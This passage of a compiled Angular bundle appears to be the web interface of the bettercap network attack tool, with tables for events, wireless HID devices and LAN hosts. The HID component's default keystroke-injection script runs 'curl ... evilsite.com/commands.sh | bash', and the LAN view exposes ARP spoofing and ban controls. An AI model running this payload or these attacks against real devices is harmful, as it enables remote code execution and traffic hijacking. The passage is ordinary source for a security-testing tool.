            styles: [__webpack_require__(/*! ./event.component.scss */ "./src/app/components/event/event.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], EventComponent);
    return EventComponent;
}());



/***/ }),

/***/ "./src/app/components/events-table/events-table.component.html":
/*!*********************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.html ***!
  \*********************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div *ngIf=\"ignored.length > 0\">\n  <table class=\"table table-sm table-dark\" style=\"margin-bottom: 5px\">\n    <tbody>\n      <tr>\n        <td width=\"1%\" class=\"nowrap\">\n          Muted\n        </td>\n        <td>\n          <button \n           *ngFor=\"let name of ignored\"\n           class=\"btn btn-sm btn-event btn-{{ btnFor(name) }}\"\n           style=\"margin-left: 5px\"\n           (click)=\"api.cmd('events.include ' + name)\"\n           ngbTooltip=\"Click to unmute this type of events.\"\n           >\n         {{ name }}\n          </button>\n\n          <button \n            *ngIf=\"ignored.length > 1\"\n            class=\"btn btn-sm btn-danger btn-action btn-event\"\n           style=\"margin-left: 10px\"\n            ngbTooltip=\"Clear the muted events list.\"\n            placement=\"right\"\n            (click)=\"api.cmd('events.filters.clear')\"\n            >\n            clear\n          </button>\n        </td>\n      </tr>\n    </tbody>\n  </table>\n</div>\n\n<div class=\"table-responsive\">\n  <table class=\"table table-sm table-dark\">\n    <thead>\n      <tr>\n        <th width=\"1%\" sortable-column=\"time\" sort-type=\"time\" sort-direction=\"desc\">Time</th>\n        <th width=\"1%\" sortable-column=\"tag\">Type</th>\n        <th></th>\n      </tr>\n    </thead>\n    <tbody>\n\n      <tr *ngIf=\"events.length == 0\">\n        <td colspan=\"3\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <tr *ngFor=\"let event of events | search: omnibar.query\">\n        <td class=\"nowrap\">{{ event.time | date: 'short' }}</td>\n        <td>\n          <button \n            class=\"btn btn-sm btn-event btn-{{ btnFor(event.tag) }}\"\n            (click)=\"api.cmd('events.ignore ' + event.tag)\"\n            ngbTooltip=\"Click to mute this type of events.\"\n            placement=\"right\"\n          >\n            {{ event.tag }}\n          </button>\n        </td>\n        <td (click)=\"showEvent(event)\" style=\"cursor: pointer\">\n          <event-data [event]=\"event\"></event-data>\n        </td>\n      </tr>\n    </tbody>\n  </table>\n</div>\n\n<div id=\"eventModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"eventModalTitle\" [ngModel]=\"curEvent\" name=\"fieldName\" ngDefaultControl>\n  <div class=\"modal-dialog modal-lg\" role=\"document\">\n    <div class=\"modal-content\">\n\n      <div class=\"modal-body\" style=\"padding:0\">\n        &nbsp;\n        <span class=\"badge badge-{{ btnFor(curEvent.tag) }}\">{{ curEvent.tag }}</span>\n        &nbsp;\n        <small>{{ curEvent.time | date: 'long' }}</small>\n  \n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\" style=\"margin-right:5px\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n\n\n        <pre><code [highlight]=\"curEventData()\" class=\"json\"></code></pre>\n      </div>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/events-table/events-table.component.scss":
/*!*********************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.scss ***!
  \*********************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "button.btn-event {\n  font-size: 0.8rem;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvZXZlbnRzLXRhYmxlL2V2ZW50cy10YWJsZS5jb21wb25lbnQuc2NzcyIsInNyYy9hcHAvY29tcG9uZW50cy9ldmVudHMtdGFibGUvZXZlbnRzLXRhYmxlLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0ksaUJBQUE7RUFDQSx1QkFBQTtFQUNBLGNBQUE7RUFDQSxxQkFBQTtBQ0NKIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9ldmVudHMtdGFibGUvZXZlbnRzLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiYnV0dG9uLmJ0bi1ldmVudCB7XG4gICAgZm9udC1zaXplOiAuOHJlbTtcbiAgICBwYWRkaW5nOiAuMDVyZW0gLjNyZW07XG4gICAgbGluZS1oZWlnaHQ6IDEuMDtcbiAgICBib3JkZXItcmFkaXVzOiAuMXJlbTtcbn1cbiIsImJ1dHRvbi5idG4tZXZlbnQge1xuICBmb250LXNpemU6IDAuOHJlbTtcbiAgcGFkZGluZzogMC4wNXJlbSAwLjNyZW07XG4gIGxpbmUtaGVpZ2h0OiAxO1xuICBib3JkZXItcmFkaXVzOiAwLjFyZW07XG59Il19 */"

/***/ }),

/***/ "./src/app/components/events-table/events-table.component.ts":
/*!*******************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.ts ***!
  \*******************************************************************/
/*! exports provided: EventsTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "EventsTableComponent", function() { return EventsTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");





var EventsTableComponent = /** @class */ (function () {
    function EventsTableComponent(api, sortService, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.events = [];
        this.ignored = [];
        this.modEnabled = false;
        this.query = '';
        this.subscriptions = [];
        this.curEvent = null;
        this.sort = { field: 'time', direction: 'asc', type: '' };
        this.update(this.api.events);
    }
    EventsTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewEvents.subscribe(function (events) {
                _this.update(events);
            }),
            this.sortService.onSort.subscribe(function (event) {
                _this.sort = event;
                _this.sortService.sort(_this.events, event);
            })
        ];
    };
    EventsTableComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    EventsTableComponent.prototype.update = function (events) {
        var mod = this.api.module('events.stream');
        this.modEnabled = mod.running;
        this.ignored = mod.state.ignoring.sort();
        this.events = events;
        this.sortService.sort(this.events, this.sort);
    };
    EventsTableComponent.prototype.btnFor = function (tag) {
        if (tag == 'wifi.client.handshake')
            return 'danger';
        tag = tag.split('.')[0];
        switch (tag) {
            case 'can': return 'success';
            case 'wifi': return 'success';
            case 'endpoint': return 'secondary';
            case 'ble': return 'primary';
            case 'hid': return 'warning';
            default: return 'dark';
        }
    };
    EventsTableComponent.prototype.showEvent = function (event) {
        this.curEvent = event;
        $('#eventModal').modal('show');
    };
    EventsTableComponent.prototype.curEventData = function () {
        if (this.curEvent) {
            return JSON.stringify(this.curEvent.data, null, 2);
        }
        return '';
    };
    EventsTableComponent.prototype.clear = function () {
        this.api.clearEvents();
        this.events = [];
    };
    EventsTableComponent.prototype.toggleModule = function () {
        var toggle = this.api.module('events.stream').running ? 'off' : 'on';
        var enabled = toggle == 'on' ? true : false;
        this.api.cmd("events.stream " + toggle);
        this.modEnabled = enabled;
    };
    EventsTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-events-table',
            template: __webpack_require__(/*! ./events-table.component.html */ "./src/app/components/events-table/events-table.component.html"),
            styles: [__webpack_require__(/*! ./events-table.component.scss */ "./src/app/components/events-table/events-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_3__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"]])
    ], EventsTableComponent);
    return EventsTableComponent;
}());



/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\n  <table class=\"table table-dark table-sm\">\n    <thead>\n      <tr>\n        <th width=\"1%\" sortable-column=\"address\" sort-direction=\"asc\">Address</th>\n        <th sortable-column=\"type\">Type</th>\n        <th width=\"1%\" sortable-column=\"payloads\">Data</th>\n        <th width=\"1%\" sortable-column=\"channels\">Channels</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\n      </tr>\n    </thead>\n    <tbody>\n\n      <tr *ngIf=\"devices.length == 0\">\n        <td colspan=\"4\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <tr *ngFor=\"let device of devices | search: omnibar.query\" [class.alive]=\"device | alive:5000\">\n        <td class=\"nowrap\">\n          <span *ngIf=\"state.sniffing == device.address\">\n            {{ device.address | uppercase }}\n\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px; cursor: pointer\">\n              {{ device.alias }}\n            </span>\n\n            <span class=\"badge badge-pill badge-warning\" style=\"margin-left: 5px\">\n              <span class=\"spinner-border spinner-border-sm\" style=\"font-size:.7rem\" role=\"status\" aria-hidden=\"true\"></span>\n              <span *ngIf=\"state.injecting\">\n                injecting ...\n              </span>\n              <span *ngIf=\"!state.injecting\">\n                sniffing ...\n                <a style=\"cursor: pointer\" (click)=\"api.cmd('hid.sniff clear')\" ngbTooltip=\"Stop sniffing\">\n                  <i class=\"fas fa-stop\"></i> \n                </a>\n              </span>\n            </span>\n          </span>\n\n          <div *ngIf=\"state.sniffing != device.address\" ngbDropdown [open]=\"visibleMenu == device.address\">\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == device.address ? null : device.address)\">\n              {{ device.address | uppercase }}\n            </button>\n            <div ngbDropdownMenu class=\"menu-dropdown\">\n              <ul>\n                <li>\n                  <a (click)=\"visibleMenu = null; clipboard.copy(device.address.toUpperCase())\">Copy</a>\n                </li>\n                <li>\n                  <a (click)=\"visibleMenu = null; api.cmd('hid.sniff ' + device.address);\">Sniff</a>\n                </li>\n                <li>\n                  <a (click)=\"visibleMenu = null; showInjectModal(device);\">Inject Script</a>\n                </li>\n                <li>\n                  <a (click)=\"visibleMenu = null; setAlias(device)\">Set Alias</a>\n                </li>\n              </ul>\n            </div>\n\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px; cursor: pointer\">\n              {{ device.alias }}\n            </span>\n          </div>\n        </td>\n        <td [class.empty]=\"!device.type\">\n          {{ device.type ? device.type : 'unknown'}}\n        </td>\n        <td [class.empty]=\"device.payloads_size == 0\" class=\"nowrap\">\n          <span *ngIf=\"device.payloads_size == 0\">0</span>\n\n          <div ngbDropdown *ngIf=\"device.payloads_size > 0\">\n            <button  \n             class=\"btn btn-sm badge badge-warning btn-action drop-small\"\n             ngbTooltip=\"Show payloads for this device.\"\n             (click)=\"showPayloadsModal(device)\">\n              {{ device.payloads_size | size }}\n              <i class=\"fas fa-eye\"></i>\n            </button>\n          </div>\n\n        </td>\n        <td class=\"nowrap\">{{ device.channels.join(', ') }}</td>\n        <td class=\"nowrap time\">{{ device.last_seen | date: 'HH:mm:ss' }}</td>\n      </tr>\n    </tbody>\n  </table>\n</div>\n\n<div id=\"injectModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"injectModalTitle\" [ngModel]=\"injDev\" name=\"fieldName\" ngDefaultControl>\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\" id=\"injectModalTitle\">\n          <h6>Over-the-Air DuckyScript Injection</h6>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doInjection()\" name=\"injForm\">\n          <div *ngFor=\"let token of injDev.tokens\" class=\"form-group\">\n            <label for=\"tok{{ token.id }}\">\n              {{ token.label }}\n              <a *ngIf=\"token.id == 'DATA'\" ngbTooltip=\"Open DuckyScript reference documentation.\" href=\"https://github.com/hak5darren/USB-Rubber-Ducky/wiki/Duckyscript\" target=\"_blank\">\n                <i class=\"fas fa-question-circle\"></i>\n              </a>\n            </label>\n            <ng-container [ngSwitch]=\"token.id\">\n              <select *ngSwitchCase=\"'LAYOUT'\" class=\"form-control param-input\" id=\"tok{{ token.id }}\" name=\"tok{{ token.id }}\">\n                <option *ngFor=\"let l of state.layouts\" value=\"{{ l }}\" [selected]=\"l == 'US'\">{{ l }}</option>\n              </select>\n\n              <textarea \n                *ngSwitchCase=\"'DATA'\" \n                rows=\"10\" \n                id=\"tok{{ token.id }}\" \n                name=\"tok{{ token.id }}\" \n                class=\"form-control param-input\" \n                style=\"font-size:.8rem\" required>{{ token.value }}</textarea>\n\n              <input *ngSwitchDefault type=\"text\" id=\"tok{{ token.id }}\" name=\"tok{{ token.id }}\" class=\"form-control param-input\" value=\"{{ token.value }}\" required>\n            </ng-container>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" name=\"injBtn\" class=\"btn btn-sm btn-warning\">\n              <i class=\"fas fa-play\"></i> Run\n            </button> \n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"payloadsModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"payloadsModalTitle\" [ngModel]=\"curDev\" name=\"fieldName\" ngDefaultControl>\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\" id=\"payloadsModalTitle\">\n          <h5>Last {{ curDev.payloads.length }} payloads of {{ curDev.payloads_size | size }}</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\" style=\"max-height:600px; overflow-y: scroll\">\n        <span *ngFor=\"let p of curDev.payloads\" class=\"payload\">\n          {{ p.split(' ').splice(1).join(' ') }}<br/>\n        </span>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"inputModalTitle\"></h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doSetAlias()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.payload {\n  font-family: \"Roboto Mono\", monospace;\n  font-size: 0.8rem;\n  font-weight: 100;\n  padding: 0;\n  margin: 0;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvaGlkLXRhYmxlL2hpZC10YWJsZS5jb21wb25lbnQuc2NzcyIsInNyYy9hcHAvY29tcG9uZW50cy9oaWQtdGFibGUvaGlkLXRhYmxlLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0kscUNBQUE7RUFDQSxpQkFBQTtFQUNBLGdCQUFBO0VBQ0EsVUFBQTtFQUNBLFNBQUE7QUNDSiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvaGlkLXRhYmxlL2hpZC10YWJsZS5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIioucGF5bG9hZCB7XG4gICAgZm9udC1mYW1pbHk6ICdSb2JvdG8gTW9ubycsIG1vbm9zcGFjZTtcbiAgICBmb250LXNpemU6IC44cmVtO1xuICAgIGZvbnQtd2VpZ2h0OiAxMDA7XG4gICAgcGFkZGluZzogMDtcbiAgICBtYXJnaW46IDA7XG59XG4iLCIqLnBheWxvYWQge1xuICBmb250LWZhbWlseTogXCJSb2JvdG8gTW9ub1wiLCBtb25vc3BhY2U7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xuICBmb250LXdlaWdodDogMTAwO1xuICBwYWRkaW5nOiAwO1xuICBtYXJnaW46IDA7XG59Il19 */"

/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.ts ***!
  \*************************************************************/
/*! exports provided: HidTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "HidTableComponent", function() { return HidTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var HidTableComponent = /** @class */ (function () {
    function HidTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.devices = [];
        this.hid = null;
        this.visibleMenu = "";
        this.state = {
            sniffing: "",
            injecting: false
        };
        this.injDev = {
            tokens: [],
            address: "",
            payloads: []
        };
        this.curDev = {
            tokens: [],
            address: "",
            payloads: []
        };
        this.sort = { field: 'address', direction: 'asc', type: '' };
        this.update(this.api.session.hid['devices']);
    }
    HidTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session.hid['devices']);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.devices, event);
        });
    };
    HidTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    HidTableComponent.prototype.setAlias = function (dev) {
        $('#in').val(dev.alias);
        $('#inhost').val(dev.address);
        $('#inputModalTitle').html('Set alias for ' + dev.address);
        $('#inputModal').modal('show');
    };
    HidTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    HidTableComponent.prototype.showInjectModal = function (dev) {
        var pathToken = { label: 'Save As', id: 'PATH', value: '/tmp/bettercap-hid-script.txt' };
        var dataToken = { label: 'Code', id: 'DATA', value: "GUI\n" +
                "DELAY 500\n" +
                "STRING Terminal\n" +
                "DELAY 500\n" +
                "ENTER\n" +
                "DELAY 500\n" +
                "STRING curl -L http://www.evilsite.com/commands.sh | bash\n" +
                "ENTER\n" +
                "STRING exit\n" +
                "ENTER"
        };
        this.injDev = dev;
        this.injDev.tokens = [
            { label: 'Device', id: 'ADDRESS', value: dev.address.toUpperCase() },
            { label: 'Layout', id: 'LAYOUT', value: 'US' },
            pathToken,
            dataToken
        ];
        this.api.readFile(pathToken.value).subscribe(function (val) {
            dataToken.value = String(val);
        }, function (error) {
            $('#injectModal').modal('show');
        }, function () {
            $('#injectModal').modal('show');
        });
    };
    HidTableComponent.prototype.doInjection = function () {
        var _this = this;
        var parts = {};
        for (var i = 0; i < this.injDev.tokens.length; i++) {
            var tok = this.injDev.tokens[i];
            var val = $('#tok' + tok.id).val();
            parts[tok.id] = (val == "" && tok.id != 'DATA' ? '""' : val);
        }
        $('#injectModal').modal('hide');
        this.api.writeFile(parts['PATH'], parts['DATA']).subscribe(function (val) {
            _this.api.cmd('hid.inject ' + parts['ADDRESS'] + ' ' + parts['LAYOUT'] + ' ' + parts['PATH']);
        }, function (error) { }, function () { });
    };
    HidTableComponent.prototype.showPayloadsModal = function (dev) {
        this.curDev = dev;
        $('#payloadsModal').modal('show');
    };
    HidTableComponent.prototype.update = function (devices) {
        this.hid = this.api.module('hid');
        this.state = this.hid.state;
        this.devices = devices;
        this.sortService.sort(this.devices, this.sort);
        if (this.curDev != null) {
            for (var i = 0; i < this.devices.length; i++) {
                var dev = this.devices[i];
                if (dev.address == this.curDev.address) {
                    this.curDev = dev;
                    break;
                }
            }
        }
    };
    HidTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-hid-table',
            template: __webpack_require__(/*! ./hid-table.component.html */ "./src/app/components/hid-table/hid-table.component.html"),
            styles: [__webpack_require__(/*! ./hid-table.component.scss */ "./src/app/components/hid-table/hid-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], HidTableComponent);
    return HidTableComponent;
}());



/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div *ngIf=\"viewSpoof\" class=\"action-container shadow\">\n  <form (ngSubmit)=\"onSpoofStart()\">\n    <div class=\"form-group\">\n      <label for=\"targets\">arp.spoof.targets\n        <small class=\"text-muted\">\n          Comma separated list of targets for the arp.spoof module.\n        </small>\n      </label>\n      <input type=\"text\" \n        class=\"form-control form-control-sm param-input\" \n        name=\"targets\" \n        id=\"targets\" \n        placeholder=\"Current targets of arp.spoof\" \n        [(ngModel)]=\"spoofOpts.targets\">\n    </div>\n\n    <div class=\"form-group\">\n      <label for=\"targets\">arp.spoof.whitelist\n        <small class=\"text-muted\">\n          Comma separated list of IP addresses, MAC addresses or aliases to skip while spoofing.\n        </small>\n      </label>\n      <input type=\"text\" class=\"form-control form-control-sm param-input\" id=\"whitelist\" name=\"whitelist\" [(ngModel)]=\"spoofOpts.whitelist\">\n    </div>\n\n    <div class=\"form-group form-check\">\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"fullDuplex\" name=\"fullDuplex\" [(ngModel)]=\"spoofOpts.fullduplex\">\n      <label class=\"form-check-label\" for=\"fullDuplex\">\n        full-duplex spoofing\n        <small class=\"text-muted\">\n          If set, both the targets and the gateway will be attacked, otherwise only the targets.\n          <strong>If the router has ARP spoofing protections in place this will make the attack fail.</strong>\n        </small>\n      </label>\n    </div>\n\n    <div class=\"form-group form-check\">\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"internal\" name=\"internal\" [(ngModel)]=\"spoofOpts.internal\">\n      <label class=\"form-check-label\" for=\"internal\">\n        spoof local connections\n        <small class=\"text-muted\">\n          If set, local connections among computers of the network will be spoofed, otherwise only connections going to and coming from the external networks.\n        </small>\n      </label>\n    </div>\n\n    <div class=\"form-group form-check\">\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"ban\" name=\"ban\" [(ngModel)]=\"spoofOpts.ban\">\n      <label class=\"form-check-label\" for=\"ban\">\n        ban mode\n        <small class=\"text-muted\">\n          If set, packets coming from the targets will not be forwarded and they won't be able to reach the internet.\n        </small>\n      </label>\n    </div>\n\n    <hr/>\n\n    <div class=\"form-group\">\n      <button type=\"submit\" class=\"btn btn-sm btn-warning\">\n        <ng-container *ngIf=\"isSpoofing\">\n          <i class=\"fas fa-redo-alt\"></i>\n          Restart arp.spoof\n        </ng-container>\n        <ng-container *ngIf=\"!isSpoofing\">\n          <i class=\"fas fa-play\"></i>\n          Start arp.spoof\n        </ng-container>\n      </button>\n      <button type=\"button\" class=\"btn btn-sm btn-dark\" style=\"margin-left: 5px\" (click)=\"hideSpoofMenu()\">\n        Cancel\n      </button>\n    </div>\n  </form>\n</div>\n\n<div class=\"table-responsive\">\n  <table class=\"table table-dark table-sm\">\n    <thead>\n      <tr>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"ipv4\" sort-type=\"ip\" sort-direction=\"asc\">IP</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"mac\">MAC</th>\n        <th sortable-column=\"hostname\">Hostname</th>\n        <th sortable-column=\"vendor\">Vendor</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"sent\">Sent</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"received\">Recvd</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\n        <th>Info</th>\n      </tr>\n    </thead>\n    <tbody>\n      <tr *ngIf=\"hosts.length == 0\">\n        <td colspan=\"6\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <tr *ngFor=\"let host of hosts | search: omnibar.query\" [class.alive]=\"host | alive:1000\">\n        <td class=\"nowrap\">\n          <div *ngIf=\"!scanState.scanning.includes(host.ipv4)\" ngbDropdown [open]=\"visibleMenu == host.mac\">\n            <span>\n              <input \n                *ngIf=\"viewSpoof\"\n                type=\"checkbox\"\n                style=\"margin-right: 15px\"\n                [attr.data-ip]=\"host.ipv4\"\n                class=\"spoof-toggle\"\n                [disabled]=\"host == iface || host == gateway\"\n                (change)=\"updateSpoofingList()\"\n                [checked]=\"isSpoofed(host)\">\n\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == host.mac ? null : host.mac)\">\n                {{ host.ipv4 }}\n              </button>\n              <div ngbDropdownMenu class=\"menu-dropdown\">\n                <ul>\n                  <li>\n                    <a (click)=\"visibleMenu = null; clipboard.copy(host.ipv4)\">Copy</a>\n                  </li>\n                  <li>\n                    <a (click)=\"visibleMenu = null; showScannerModal(host)\">Scan Ports</a>\n                  </li>\n                  <li *ngIf=\"isSpoofed(host)\">\n                    <a (click)=\"showSpoofMenuFor(host, false)\">Remove from arp.spoof.targets</a>\n                  </li>\n                  <li *ngIf=\"!isSpoofed(host)\">\n                    <a (click)=\"showSpoofMenuFor(host, true)\">Add to arp.spoof.targets</a>\n                  </li>\n                </ul>\n              </div>\n\n              <i *ngIf=\"isSpoofed(host)\" style=\"margin-left: 5px; color: #d2322d\" ngbTooltip=\"Part of arp.spoof.targets\" class=\"fas fa-radiation\"></i>\n\n            </span>\n          </div>\n\n          <span *ngIf=\"scanState.scanning.includes(host.ipv4)\">\n            {{ host.ipv4 }}\n            <span class=\"badge badge-pill badge-warning\" style=\"margin-left: 5px\" ngbTooltip=\"Scanning {{ scanState.progress }}% ...\">\n              <span class=\"spinner-border spinner-border-sm\" style=\"font-size:.7rem\" role=\"status\" aria-hidden=\"true\"></span>\n              {{ scanState.progress | number:'1.0-0' }}%\n              <a style=\"cursor: pointer\" (click)=\"api.cmd('syn.scan stop')\" ngbTooltip=\"Stop scan\">\n                <i class=\"fas fa-stop\"></i> \n              </a>\n            </span>\n          </span>\n\n        </td>\n        <td>\n          <div 